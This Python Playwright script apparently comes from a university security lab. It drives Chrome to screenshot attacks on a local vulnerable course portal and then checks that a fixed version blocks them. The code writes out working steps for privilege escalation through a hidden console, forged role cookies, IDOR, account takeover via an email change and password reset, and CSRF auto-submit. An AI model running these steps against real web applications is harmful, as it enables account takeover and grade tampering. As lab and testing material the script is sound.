#!/usr/bin/env python3
"""Capture REAL browser screenshots of the attacks by driving the installed
Google Chrome with Playwright against the live servers. No rendered cards:
every PNG is an actual page of the running app.

  python attacks/capture_real.py
  -> evidence/screenshots_real/*.png

Needs: vulnerable portal :5002, fixed portal :5003, attacker pages on :8000.
Browser-visible attacks only (Part 2 + Part 3 + step-24 refusals). Header/token
and pure-API steps (Part 1 JWT/enum/reset, the PUT e-mail change, the forged
Referer) are request-level and belong in Burp Repeater.
"""
import os
import subprocess

from playwright.sync_api import sync_playwright

VULN = "http://127.0.0.1:5002"
FIXED = "http://127.0.0.1:5003"
ATTACKER = "http://127.0.0.1:8000"
PW = "Portal1234!"
OUT = "evidence/screenshots_real"
RESET_VULN = "/private/tmp/claude-501/s/517969853962/scratchpad/vuln-portal"
RESET_FIXED = "/Users/mayazeaiter/Desktop/LAB MAYA/course-portal"
PYBIN = "/Users/mayazeaiter/Desktop/LAB MAYA/course-portal/.venv/bin/python"

os.makedirs(OUT, exist_ok=True)


def reset(cwd):
    subprocess.run([PYBIN, "run.py", "--reset"], cwd=cwd, capture_output=True)


def main():
    with sync_playwright() as p:
        browser = p.chromium.launch(channel="chrome", headless=True)

        def new_ctx():
            return browser.new_context(viewport={"width": 1200, "height": 850},
                                       device_scale_factor=2)

        def login(ctx, base, user):
            pg = ctx.new_page()
            pg.goto(base + "/login")
            pg.fill('input[name="username"]', user)
            pg.fill('input[name="password"]', PW)
            pg.click('button[type="submit"]')
            pg.wait_for_load_state("networkidle")
            return pg

        def shot(pg, name):
            path = os.path.join(OUT, name + ".png")
            pg.screenshot(path=path, full_page=True)
            print("  ", path)

        # ================= PART 2 (vulnerable :5002) =================
        reset(RESET_VULN)

        # Attack 6 — registrar console + make lina instructor + /api/me
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        pg.goto(VULN + "/robots.txt"); shot(pg, "p2_a6_1_robots_leak")
        pg.goto(VULN + "/registrar-x9k2"); shot(pg, "p2_a6_2_console_open")
        pg.fill('input[name="username"]', "lina")
        pg.fill('input[name="role"]', "instructor")
        pg.click('button[type="submit"]'); pg.wait_for_load_state("networkidle")
        shot(pg, "p2_a6_3_role_set")
        pg.goto(VULN + "/api/me"); shot(pg, "p2_a6_4_api_me_instructor")
        ctx.close(); reset(RESET_VULN)

        # Attack 7 — role cookie: 403 then 200
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        pg.goto(VULN + "/gradebook/1"); shot(pg, "p2_a7_1_gradebook_403")
        ctx.add_cookies([{"name": "role", "value": "ta",
                          "url": VULN}])
        pg.goto(VULN + "/gradebook/1"); shot(pg, "p2_a7_2_gradebook_200")
        ctx.close(); reset(RESET_VULN)

        # Attack 8 — GET releases grades
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        pg.goto(VULN + "/staff/release/1"); shot(pg, "p2_a8_1_get_release")
        ctx.add_cookies([{"name": "role", "value": "ta", "url": VULN}])
        pg.goto(VULN + "/gradebook/1"); shot(pg, "p2_a8_2_gradebook_released")
        ctx.close(); reset(RESET_VULN)

        # Attack 9 — IDOR: read sami's submission + private feedback
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        pg.goto(VULN + "/submissions/3"); shot(pg, "p2_a9_idor_submission3")
        ctx.close(); reset(RESET_VULN)

        # Attacks 10-12 — takeover: inbox has dr_haddad's reset link; login as him
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        ctx.request.put(VULN + "/api/users/2/email",
                        data='{"email": "lina@portal.lab"}',
                        headers={"Content-Type": "application/json"})
        ctx.request.post(VULN + "/forgot", form={"username": "dr_haddad"})
        pg.goto(VULN + "/inbox"); shot(pg, "p2_a10_1_inbox_reset_link")
        # follow the link in the inbox and set a new password
        import re
        body = pg.content()
        m = re.search(r"reset\?token=([A-Za-z0-9_\-]+)", body)
        token = m.group(1)
        pg.goto(VULN + f"/reset?token={token}")
        pg.fill('input[name="new_password"]', "Takeover1!")
        pg.click('button[type="submit"]'); pg.wait_for_load_state("networkidle")
        ctx.close()
        ctx2 = new_ctx(); pg2 = login(ctx2, VULN, "dr_haddad")  # try seed pw first
        # the seed pw no longer works; log in with the attacker's password
        pg2.goto(VULN + "/login")
        pg2.fill('input[name="username"]', "dr_haddad")
        pg2.fill('input[name="password"]', "Takeover1!")
        pg2.click('button[type="submit"]'); pg2.wait_for_load_state("networkidle")
        pg2.goto(VULN + "/api/me"); shot(pg2, "p2_a10_2_api_me_dr_haddad")
        ctx2.close(); reset(RESET_VULN)

        # Attack 13 — multi-step bypass: confirm without step 1, show gradebook
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        ctx.request.post(VULN + "/submissions/1/change/confirm",
                         form={"grade": "A+", "confirmed": "true"})
        ctx.add_cookies([{"name": "role", "value": "ta", "url": VULN}])
        pg.goto(VULN + "/gradebook/1"); shot(pg, "p2_a13_gradebook_Aplus")
        ctx.close(); reset(RESET_VULN)

        # Attack 14 — forged Referer adds lina as TA; then materials open
        ctx = new_ctx(); pg = login(ctx, VULN, "lina")
        pg.goto(VULN + "/courses/2/materials"); shot(pg, "p2_a14_1_materials_403")
        ctx.request.post(VULN + "/courses/2/staff/add",
                         form={"username": "lina"},
                         headers={"Referer": VULN + "/registrar"})
        pg.goto(VULN + "/courses/2/materials"); shot(pg, "p2_a14_2_materials_200")
        ctx.close(); reset(RESET_VULN)

        # ================= PART 3 CSRF (attacker :8000) =================
        # Attack 16 — open grade.html as dr_haddad; it auto-POSTs
        ctx = new_ctx(); pg = login(ctx, VULN, "dr_haddad")
        pg.goto(ATTACKER + "/grade.html"); pg.wait_for_load_state("networkidle")
        shot(pg, "p3_a16_1_autosubmit_result")
        pg.goto(VULN + "/gradebook/1"); shot(pg, "p3_a16_2_gradebook_Aplus")
        ctx.close(); reset(RESET_VULN)

        # Attack 17 — open release.html, click the link
        ctx = new_ctx(); pg = login(ctx, VULN, "dr_haddad")
        pg.goto(ATTACKER + "/release.html"); shot(pg, "p3_a17_1_link_page")
        pg.click("a"); pg.wait_for_load_state("networkidle")
        shot(pg, "p3_a17_2_released")
        ctx.close(); reset(RESET_VULN)

        # ================= STEP 24 (fixed :5003) =================
        reset(RESET_FIXED)
        ctx = new_ctx(); pg = login(ctx, FIXED, "lina")
        pg.goto(FIXED + "/registrar-x9k2"); shot(pg, "s24_a6_console_403")
        pg.goto(FIXED + "/submissions/3"); shot(pg, "s24_a9_idor_404")
        pg.goto(FIXED + "/gradebook/1"); shot(pg, "s24_a7_gradebook_403")
        # legitimate use still works
        pg.goto(FIXED + "/submissions/1"); shot(pg, "s24_legit_own_submission")
        pg.goto(FIXED + "/courses/1/materials"); shot(pg, "s24_legit_materials")
        ctx.close()
        # CSRF refused on fixed: open the attacker page as dr_haddad -> no change
        reset(RESET_FIXED)
        # point grade.html at the fixed port for this check
        import pathlib
        gp = pathlib.Path("attacker/grade.html").read_text()
        tmp = pathlib.Path("/private/tmp/claude-501/s/517969853962/scratchpad/attacker_fixed")
        tmp.mkdir(parents=True, exist_ok=True)
        (tmp / "grade.html").write_text(gp.replace("5002", "5003"))
        srv = subprocess.Popen(["python3", "-m", "http.server", "8001",
                                "--bind", "127.0.0.1"], cwd=str(tmp),
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        import time; time.sleep(1)
        ctx = new_ctx(); pg = login(ctx, FIXED, "dr_haddad")
        pg.goto("http://127.0.0.1:8001/grade.html"); pg.wait_for_load_state("networkidle")
        shot(pg, "s24_csrf_refused")
        ctx.close(); srv.terminate()

        browser.close()
    print("\nDone ->", OUT)


if __name__ == "__main__":
    main()
